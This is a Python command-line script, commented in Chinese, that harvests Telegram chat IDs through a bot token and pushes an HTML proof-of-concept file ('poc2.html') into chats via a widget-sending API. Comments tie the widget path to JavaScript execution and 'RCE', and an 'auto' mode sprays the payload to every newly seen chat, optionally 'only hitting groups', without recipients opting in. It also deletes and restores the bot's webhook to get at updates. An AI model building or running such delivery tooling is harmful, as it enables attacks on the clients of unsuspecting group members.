#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
tg_widget.py — Telegram Bot sendWidget / sendMessage(HTML) 投递 + chat_id(tgid) 收集

对应 Telegram Bot API 方法：
  sendWidget      : chat_id, html(1-32768B; zlib level9 压缩后 <=4096B), caption,
                    parse_mode, width, height, allow_queries, ...
  sendMessage     : chat_id, text, parse_mode=HTML
  getUpdates      : 拉 update -> 拿 chat.id (群号, 负数) / from.id (用户号)
  getWebhookInfo  : 查 webhook 是否占用了 getUpdates（409 时）
  deleteWebhook / setWebhook : 备份-删除-恢复 webhook
  getChat / getMe

典型流程（群里有机器人 -> 群里任何人发消息 -> 拿 tgid -> 往群发 widget）：
  export TG_BOT_TOKEN='123456789:AA...'
  python3 tg_widget.py me
  python3 tg_widget.py chats                        # 列出 getUpdates 里能见到的所有 chat_id
  python3 tg_widget.py watch -s 120                 # 盯 120 秒，群里有人说话立刻打出 chat_id
  python3 tg_widget.py probe  --chat-id -1001234567890 --file poc2.html
  python3 tg_widget.py send   --chat-id -1001234567890 --file poc2.html --via widget
  python3 tg_widget.py send   --chat-id -1001234567890 --file poc2.html --via message

仅用标准库（urllib），不需要 pip 安装。
"""
import argparse
import json
import os
import sys
import time
import zlib
import urllib.error
import urllib.parse
import urllib.request

DEFAULT_API = "https://api.telegram.org"
DEFAULT_TOKEN_ENV = "TG_BOT_TOKEN"
DEFAULT_HTML_MAX_RAW = 32768
DEFAULT_HTML_MAX_ZLIB = 4096


# --------------------------------------------------------------------------- #
# HTTP 层
# --------------------------------------------------------------------------- #
def _opener(proxy):
    handlers = []
    if proxy:
        handlers.append(urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
    return urllib.request.build_opener(*handlers)


def api_call(token, method, payload=None, api_base=DEFAULT_API, proxy=None, timeout=60):
    """POST urlencoded -> dict。永不抛异常，返回 {ok:..., ...}。"""
    url = "%s/bot%s/%s" % (api_base.rstrip("/"), token, method)
    data = urllib.parse.urlencode(
        {k: v for k, v in (payload or {}).items() if v is not None}
    ).encode("utf-8")
    req = urllib.request.Request(url, data=data, method="POST")
    opener = _opener(proxy)
    try:
        with opener.open(req, timeout=timeout) as r:
            body = r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        body = e.read().decode("utf-8", "replace")
        try:
            j = json.loads(body)
            j.setdefault("http_status", e.code)
            return j
        except Exception:
            return {"ok": False, "http_status": e.code, "raw": body[:2000]}
    except Exception as e:  # 网络错误/超时
        return {"ok": False, "error": repr(e)}
    try:
        return json.loads(body)
    except Exception:
        return {"ok": False, "raw": body[:2000]}

def need_token(args):
    token = args.token or os.environ.get(DEFAULT_TOKEN_ENV, "").strip()
    if not token:
        sys.stderr.write("[-] 缺 token: 传 --token 或 export TG_BOT_TOKEN=123456:ABC...\n")
        sys.exit(2)
    return token

def jprint(obj):
    print(json.dumps(obj, ensure_ascii=False, indent=2))

def err_hint(r):
    """把常见 Bot API 错误翻译成下一步动作。"""
    d = (r.get("description") or "").lower()
    code = r.get("error_code") or r.get("http_status")
    hints = []
    if code == 409 or "terminated by other getupdates" in d or "webhook" in d:
        hints.append("getUpdates 被 webhook 占用：先 `python3 tg_widget.py hookinfo`，再 `drop-webhook` 备份删除后可恢复。")
    if "chat not found" in d:
        hints.append("chat_id 错，或 bot 不在该群/未与该用户会话过：先 `chats`/`watch` 拿真实 id。")
    if "input_media_widget_not_allowed" in d:
        hints.append("Telegram 服务端已全局关闭 widget 发送（自 2026-11-13 起，所有 bot / 所有 chat 一律 INPUT_MEDIA_WIDGET_NOT_ALLOWED，"
                     "含私聊；官方 tdlib/telegram-bot-api#947 称 'Currently, it is impossible to enable widgets in production'，无申请渠道）。"
                     "这不是 chat 类型或关注状态问题；降级只能 `--via message --parse-mode HTML`（纯文本，不执行 JS，无 RCE），"
                     "或等官方恢复后原样重放本命令。")
    if "only to private chats" in d:
        hints.append("官方限制 sendWidget 仅私聊可用：改用 `--via message` 发 HTML 文本，或让目标用户先 /start 后发私聊 chat_id。")
    if "can't parse entities" in d or "unsupported start tag" in d:
        hints.append("sendMessage(parse_mode=HTML) 只认 Telegram 支持的少数标签(<b><i><a><code><pre>...)；完整 widget HTML 只能走 sendWidget。")
    if "too long" in d or "too big" in d or "must not exceed" in d:
        hints.append("html 超限：raw<=32768B 且 zlib9<=4096B，用 `size` 子命令核查。")
    if "forbidden" in d or code == 403:
        hints.append("bot 被踢/被禁/无权在该会话发消息。")
    return hints


# --------------------------------------------------------------------------- #
# update -> chat 提取
# --------------------------------------------------------------------------- #
MSG_KEYS = ("message", "edited_message", "channel_post", "edited_channel_post",
            "my_chat_member", "chat_member", "chat_join_request")


def extract_chats(updates):
    """把 getUpdates 的 update 列表压成 {chat_id: {...}}。"""
    out = {}
    for u in updates or []:
        for k in MSG_KEYS:
            m = u.get(k)
            if not isinstance(m, dict):
                continue
            chat = m.get("chat") or {}
            cid = chat.get("id")
            if cid is None:
                continue
            rec = out.setdefault(cid, {
                "chat_id": cid,
                "type": chat.get("type"),
                "title": chat.get("title"),
                "username": chat.get("username"),
                "from_ids": set(),
                "last_text": "",
                "update_id": None,
            })
            rec["update_id"] = u.get("update_id")
            frm = m.get("from") or {}
            if frm.get("id") is not None:
                rec["from_ids"].add(frm["id"])
            t = m.get("text") or m.get("caption") or ""
            if t:
                rec["last_text"] = t[:120]
    for rec in out.values():
        rec["from_ids"] = sorted(rec["from_ids"])
    return out


def print_chats(chats):
    if not chats:
        print("[!] getUpdates 里没有带 chat 的 update（机器人没被拉群 / 群里没人说话 / webhook 占着 / privacy mode 没关）")
        return
    print("%-16s %-11s %-28s %-22s %-12s %s" % ("chat_id", "type", "title", "username", "from_id", "last_text"))
    print("-" * 120)
    for cid, r in sorted(chats.items(), key=lambda kv: str(kv[0])):
        print("%-16s %-11s %-28s %-22s %-12s %s" % (
            cid, r.get("type") or "", (r.get("title") or "")[:26],
            ("@" + r["username"]) if r.get("username") else "",
            ",".join(str(x) for x in r["from_ids"][:3]),
            (r.get("last_text") or "").replace("\n", " ")[:60],
        ))


# --------------------------------------------------------------------------- #
# 子命令
# --------------------------------------------------------------------------- #
def cmd_me(args, token):
    jprint(api_call(token, "getMe", {}, args.api, args.proxy, 20))


def cmd_init(args, token):
    """一键自检: getMe -> webhook -> getUpdates/chats -> (有群) probe sendWidget -> 下一步提示"""
    me = api_call(token, "getMe", {}, args.api, args.proxy, 20)
    if not me.get("ok"):
        print("[!] getMe 失败:", json.dumps(me, ensure_ascii=False)[:400])
        for h in err_hint(me):
            print("    ->", h)
        return
    r0 = me.get("result") or {}
    print("[1] getMe OK  @%s  id=%s" % (r0.get("username"), r0.get("id")))

    hi = api_call(token, "getWebhookInfo", {}, args.api, args.proxy, 20)
    hres = hi.get("result") or {}
    url = hres.get("url") or ""
    print("[2] webhook: %s   pending_updates=%s" % (url or "(none)", hres.get("pending_update_count")))
    if url:
        if args.drop_webhook:
            import json as _json
            with open("webhook_backup.json", "w", encoding="utf-8") as f:
                _json.dump({"url": url, "webhook_info": hi}, f, ensure_ascii=False, indent=2)
            dw = api_call(token, "deleteWebhook", {"drop_pending_updates": "false"}, args.api, args.proxy, 20)
            print("    [*] 备份到 webhook_backup.json -> deleteWebhook:", "OK" if dw.get("ok") else dw)
        else:
            print("    -> getUpdates 会被 409 挡住: 加 --drop-webhook 自动备份删除，或手动 drop-webhook")

    r = api_call(token, "getUpdates", {"timeout": 0, "limit": 100}, args.api, args.proxy, 30)
    if not r.get("ok"):
        print("[3] getUpdates 失败:", json.dumps(r, ensure_ascii=False)[:500])
        for h in err_hint(r):
            print("    ->", h)
        return
    chats = extract_chats(r.get("result"))
    print("[3] getUpdates: %d 个 chat" % len(chats))
    print_chats(chats)

    groups = {cid: c for cid, c in chats.items() if (c.get("type") in ("group", "supergroup"))}
    if not groups:
        print("\n[4] 还没看到群 chat：")
        print("    ① 把 bot 拉进目标群（群名/群 id）；② @BotFather -> /setprivacy -> 该 bot -> Disable；")
        print("    ③ 群里让人随便发一句话（或 @bot 一次），再跑: python3 tg_widget.py watch -s 120")
        return
    if args.file:
        print("\n[4] probe sendWidget -> 群 chat（官方文档写 production 仅私聊，实测为准）")
        html = read_html(args.file)
        for cid in groups:
            payload = {"chat_id": cid, "html": html}
            if args.allow_queries:
                payload["allow_queries"] = "true"
            pr = api_call(token, "sendWidget", payload, args.api, args.proxy, 60)
            print("    chat_id=%s -> ok=%s %s" % (cid, pr.get("ok"),
                  ("" if pr.get("ok") else "err=%s %s" % (pr.get("error_code"), pr.get("description")))))
            if not pr.get("ok"):
                for h in err_hint(pr):
                    print("        ->", h)
            else:
                print("        [+] 群聊 sendWidget 放行！message_id=%s" % ((pr.get("result") or {}).get("message_id")))
    else:
        print("\n[4] 下一步: python3 tg_widget.py probe --chat-id %s --file poc2.html" % list(groups)[0])
        print("            然后: python3 tg_widget.py send  --chat-id %s --file poc2.html --via widget --allow-queries" % list(groups)[0])

def cmd_chats(args, token):
    payload = {"timeout": 0, "limit": 100}
    if args.offset is not None:
        payload["offset"] = args.offset
    r = api_call(token, "getUpdates", payload, args.api, args.proxy, 30)
    if not r.get("ok"):
        print("[!] getUpdates 失败:", json.dumps(r, ensure_ascii=False)[:1500])
        for h in err_hint(r):
            print("    ->", h)
        sys.exit(1)
    chats = extract_chats(r.get("result"))
    if args.json:
        jprint({str(k): v for k, v in chats.items()})
    else:
        print_chats(chats)

def cmd_watch(args, token):
    offset = None
    end = time.time() + args.seconds if args.seconds else None
    seen = set()
    print("[*] watch getUpdates... (ctrl-c 停)")
    while True:
        if end and time.time() > end:
            break
        payload = {"timeout": args.poll_timeout, "limit": 100}
        if offset is not None:
            payload["offset"] = offset
        r = api_call(token, "getUpdates", payload, args.api, args.proxy, args.poll_timeout + 20)
        if not r.get("ok"):
            print("[!] getUpdates error:", json.dumps(r, ensure_ascii=False)[:800])
            for h in err_hint(r):
                print("    ->", h)
            if (r.get("http_status") or r.get("error_code")) == 409:
                break
            time.sleep(2)
            continue
        for u in r.get("result", []):
            offset = u["update_id"] + 1
            chats = extract_chats([u])
            for cid, c in chats.items():
                key = (cid, u["update_id"])
                if key in seen:
                    continue
                seen.add(key)
                print(json.dumps({
                    "update_id": u["update_id"], "chat_id": cid, "type": c.get("type"),
                    "title": c.get("title"), "username": c.get("username"),
                    "from_ids": c.get("from_ids"), "text": c.get("last_text"),
                }, ensure_ascii=False))

def cmd_hookinfo(args, token):
    jprint(api_call(token, "getWebhookInfo", {}, args.api, args.proxy, 20))

def cmd_drop_webhook(args, token):
    info = api_call(token, "getWebhookInfo", {}, args.api, args.proxy, 20)
    url = ((info.get("result") or {}).get("url") or "")
    save = args.save or "webhook_backup.json"
    with open(save, "w", encoding="utf-8") as f:
        json.dump({"url": url, "webhook_info": info}, f, ensure_ascii=False, indent=2)
    print("[*] 已备份 webhook 信息到", os.path.abspath(save), "url=", url or "(空)")
    jprint(api_call(token, "deleteWebhook", {"drop_pending_updates": "false"}, args.api, args.proxy, 20))

def cmd_restore_webhook(args, token):
    with open(args.file, "r", encoding="utf-8") as f:
        b = json.load(f)
    url = b.get("url") or ""
    if not url:
        print("[!] 备份里 url 为空，无需恢复")
        return
    jprint(api_call(token, "setWebhook", {"url": url}, args.api, args.proxy, 30))

def cmd_getchat(args, token):
    jprint(api_call(token, "getChat", {"chat_id": args.chat_id}, args.api, args.proxy, 20))

def read_html(path):
    if path == "-":
        return sys.stdin.read()
    with open(path, "rb") as f:
        return f.read().decode("utf-8", "replace")

def cmd_size(args, token):
    html = read_html(args.file)
    raw = len(html.encode("utf-8"))
    z = len(zlib.compress(html.encode("utf-8"), 9))
    print(json.dumps({
        "file": args.file, "raw_bytes": raw, "zlib9_bytes": z,
        "raw_ok(<=32768)": raw <= DEFAULT_HTML_MAX_RAW,
        "zlib_ok(<=4096)": z <= DEFAULT_HTML_MAX_ZLIB,
    }, ensure_ascii=False, indent=2))

def cmd_send(args, token):
    html = read_html(args.file)
    raw_b = len(html.encode("utf-8"))
    z_b = len(zlib.compress(html.encode("utf-8"), 9))

    if args.via == "widget":
        if raw_b > DEFAULT_HTML_MAX_RAW or z_b > DEFAULT_HTML_MAX_ZLIB:
            print("[!] sendWidget 限制: raw<=32768 且 zlib9<=4096；当前 raw=%d zlib9=%d" % (raw_b, z_b))
            sys.exit(1)
        payload = {"chat_id": args.chat_id, "html": html}
        if args.caption:
            payload["caption"] = args.caption
        if args.parse_mode:
            payload["parse_mode"] = args.parse_mode
        if args.width:
            payload["width"] = args.width
        if args.height:
            payload["height"] = args.height
        if args.thread_id:
            payload["message_thread_id"] = args.thread_id
        if args.allow_queries:
            payload["allow_queries"] = "true"
        if args.protect_content:
            payload["protect_content"] = "true"
        if args.disable_notification:
            payload["disable_notification"] = "true"
        method = "sendWidget"
    else:
        payload = {"chat_id": args.chat_id, "text": html}
        if args.parse_mode:
            payload["parse_mode"] = args.parse_mode
        if args.thread_id:
            payload["message_thread_id"] = args.thread_id
        if args.disable_notification:
            payload["disable_notification"] = "true"
        method = "sendMessage"

    if args.dry_run:
        p = dict(payload)
        if "html" in p:
            p["html"] = "<%d bytes>" % raw_b
        if "text" in p:
            p["text"] = "<%d bytes>" % raw_b
        print(json.dumps({"method": method, "payload": p}, ensure_ascii=False, indent=2))
        return

    print("[*] %s chat_id=%s file=%s raw=%dB zlib9=%dB" % (method, args.chat_id, args.file, raw_b, z_b))
    r = api_call(token, method, payload, args.api, args.proxy, 60)
    jprint(r)
    if not r.get("ok"):
        for h in err_hint(r):
            print("    ->", h)
        sys.exit(1)
    res = r.get("result") or {}
    print("[+] sent: message_id=%s chat_id=%s" % (res.get("message_id"), ((res.get("chat") or {}).get("id"))))

def send_html(token, args, chat_id, html, chat_type=None):
    """对单个 chat 投递 html；返回 Bot API 响应 dict。"""
    if args.via == "widget":
        payload = {"chat_id": chat_id, "html": html}
        if getattr(args, "caption", None):
            payload["caption"] = args.caption
        if getattr(args, "parse_mode", None):
            payload["parse_mode"] = args.parse_mode
        if getattr(args, "width", None):
            payload["width"] = args.width
        if getattr(args, "height", None):
            payload["height"] = args.height
        if getattr(args, "thread_id", None):
            payload["message_thread_id"] = args.thread_id
        if getattr(args, "allow_queries", False):
            payload["allow_queries"] = "true"
        method = "sendWidget"
    else:
        payload = {"chat_id": chat_id, "text": html}
        if getattr(args, "parse_mode", None):
            payload["parse_mode"] = args.parse_mode
        if getattr(args, "thread_id", None):
            payload["message_thread_id"] = args.thread_id
        method = "sendMessage"
    return api_call(token, method, payload, args.api, args.proxy, 60)


def cmd_auto(args, token):
    """一键：watch getUpdates -> 首次见到 chat 就自动投递 html（不关注机器人也可触发）。"""
    offset = None
    end = time.time() + args.seconds if args.seconds else None
    seen = set()
    html = read_html(args.file)
    raw_b = len(html.encode("utf-8"))
    z_b = len(zlib.compress(html.encode("utf-8"), 9))
    print("[*] auto: via=%s raw=%dB zlib9=%dB  (ctrl-c 停)" % (args.via, raw_b, z_b))
    while True:
        if end and time.time() > end:
            break
        payload = {"timeout": args.poll_timeout, "limit": 100}
        if offset is not None:
            payload["offset"] = offset
        r = api_call(token, "getUpdates", payload, args.api, args.proxy, args.poll_timeout + 20)
        if not r.get("ok"):
            print("[!] getUpdates 失败:", json.dumps(r, ensure_ascii=False)[:600])
            for h in err_hint(r):
                print("    ->", h)
            break
        for u in r.get("result", []):
            offset = u["update_id"] + 1
            for cid, c in extract_chats([u]).items():
                if cid in seen:
                    continue
                seen.add(cid)
                ctype = c.get("type")
                print("[*] 新 chat: %s type=%s title=%s from=%s" % (
                    cid, ctype, c.get("title"), c.get("from_ids")))
                if args.exclude_private and ctype == "private":
                    continue
                if args.dry_run:
                    print("    (dry-run) 将 sendWidget/sendMessage ->", cid)
                    continue
                rr = send_html(token, args, cid, html, ctype)
                if rr.get("ok"):
                    res = rr.get("result") or {}
                    print("    [+] sent message_id=%s chat_id=%s" % (res.get("message_id"), (res.get("chat") or {}).get("id")))
                else:
                    print("    [-] 失败:", json.dumps(rr, ensure_ascii=False)[:300])
                    for h in err_hint(rr):
                        print("        ->", h)


def cmd_probe(args, token):
    """探一个 chat 是否收得下 sendWidget，以及 chat 是什么类型。"""
    print("[*] getChat:", args.chat_id)
    gc = api_call(token, "getChat", {"chat_id": args.chat_id}, args.api, args.proxy, 20)
    chat_type = ((gc or {}).get("result") or {}).get("type")
    print("    ok=%s type=%s" % (gc.get("ok"), chat_type))
    if not gc.get("ok"):
        print("    ", json.dumps(gc, ensure_ascii=False)[:600])

    html = read_html(args.file)
    raw_b = len(html.encode("utf-8"))
    z_b = len(zlib.compress(html.encode("utf-8"), 9))
    print("[*] sendWidget probe: raw=%dB zlib9=%dB" % (raw_b, z_b))
    payload = {"chat_id": args.chat_id, "html": html}
    if args.allow_queries:
        payload["allow_queries"] = "true"
    r = api_call(token, "sendWidget", payload, args.api, args.proxy, 60)
    jprint(r)
    if r.get("ok"):
        print("[+] sendWidget 可用（该 chat 类型=%s）" % chat_type)
    else:
        print("[-] sendWidget 被拒（chat type=%s）" % chat_type)
        for h in err_hint(r):
            print("    ->", h)


# --------------------------------------------------------------------------- #
# argparse
# --------------------------------------------------------------------------- #
def main():
    ap = argparse.ArgumentParser(description="Telegram Bot sendWidget/sendMessage(HTML) 投递 + chat_id 收集")
    ap.add_argument("--token", default=None, help="bot token（默认 env TG_BOT_TOKEN）")
    ap.add_argument("--api", default=os.environ.get("TG_API_BASE", DEFAULT_API), help="API base，默认 https://api.telegram.org")
    ap.add_argument("--proxy", default=os.environ.get("TG_PROXY") or None, help="http://127.0.0.1:8080 或 socks5://127.0.0.1:1080（urllib 仅支持 http 代理）")
    sub = ap.add_subparsers(dest="cmd", required=True)

    s = sub.add_parser("me", help="getMe")
    s = sub.add_parser("init", help="一键自检: getMe -> webhook -> chats -> 有群就 probe sendWidget")
    s.add_argument("--drop-webhook", action="store_true", help="有 webhook 时备份并自动删除")
    s.add_argument("--file", default=None, help="有群时拿这个 html 去 probe sendWidget")
    s.add_argument("--allow-queries", action="store_true")
    s = sub.add_parser("chats", help="getUpdates -> 列 chat_id / type / username")
    s.add_argument("--offset", type=int)
    s.add_argument("--json", action="store_true")
    s = sub.add_parser("watch", help="持续 getUpdates 盯新 chat / 群消息")
    s.add_argument("-s", "--seconds", type=int, default=60, help="盯多久（0=一直）")
    s.add_argument("--poll-timeout", type=int, default=20)
    s = sub.add_parser("hookinfo", help="getWebhookInfo")
    s = sub.add_parser("drop-webhook", help="备份当前 webhook 并 deleteWebhook（让 getUpdates 可用）")
    s.add_argument("--save", default="webhook_backup.json")
    s = sub.add_parser("restore-webhook", help="从备份文件 setWebhook 恢复")
    s.add_argument("--file", default="webhook_backup.json")
    s = sub.add_parser("getchat", help="getChat")
    s.add_argument("--chat-id", required=True)
    s = sub.add_parser("size", help="查 html 的 raw / zlib9 体积是否合规")
    s.add_argument("--file", required=True)
    s = sub.add_parser("send", help="sendWidget / sendMessage")
    s.add_argument("--chat-id", required=True, help="群 id 负数 -100...；或 @supergroupusername")
    s.add_argument("--file", required=True, help="html 文件（- 读 stdin）")
    s.add_argument("--via", choices=["widget", "message"], default="widget")
    s.add_argument("--caption", default=None)
    s.add_argument("--parse-mode", default=None, help="caption 或 text 的解析模式，如 HTML")
    s.add_argument("--width", type=int, default=None)
    s.add_argument("--height", type=int, default=None)
    s.add_argument("--thread-id", type=int, default=None)
    s.add_argument("--allow-queries", action="store_true")
    s.add_argument("--protect-content", action="store_true")
    s.add_argument("--disable-notification", action="store_true")
    s.add_argument("--dry-run", action="store_true")
    s = sub.add_parser("probe", help="对一个 chat 试 sendWidget，判群聊是否放行")
    s.add_argument("--chat-id", required=True)
    s.add_argument("--file", required=True)
    s.add_argument("--allow-queries", action="store_true")
    s = sub.add_parser("auto", help="watch getUpdates，发现新 chat 就自动投递 html（一键不关注触发）")
    s.add_argument("--file", required=True, help="html 文件（- 读 stdin）")
    s.add_argument("--via", choices=["widget", "message"], default="widget")
    s.add_argument("-s", "--seconds", type=int, default=300)
    s.add_argument("--poll-timeout", type=int, default=20)
    s.add_argument("--caption", default=None)
    s.add_argument("--parse-mode", default=None)
    s.add_argument("--width", type=int, default=None)
    s.add_argument("--height", type=int, default=None)
    s.add_argument("--thread-id", type=int, default=None)
    s.add_argument("--allow-queries", action="store_true")
    s.add_argument("--exclude-private", action="store_true", help="跳过私聊 chat，只打群")
    s.add_argument("--dry-run", action="store_true")

    args = ap.parse_args()

    if args.cmd == "size":
        cmd_size(args, None)
        return
    token = need_token(args)
    table = {
        "me": cmd_me, "init": cmd_init, "chats": cmd_chats, "watch": cmd_watch, "hookinfo": cmd_hookinfo,
        "drop-webhook": cmd_drop_webhook, "restore-webhook": cmd_restore_webhook,
        "getchat": cmd_getchat, "send": cmd_send, "probe": cmd_probe,
        "auto": cmd_auto,
    }
    table[args.cmd](args, token)


if __name__ == "__main__":
    main()
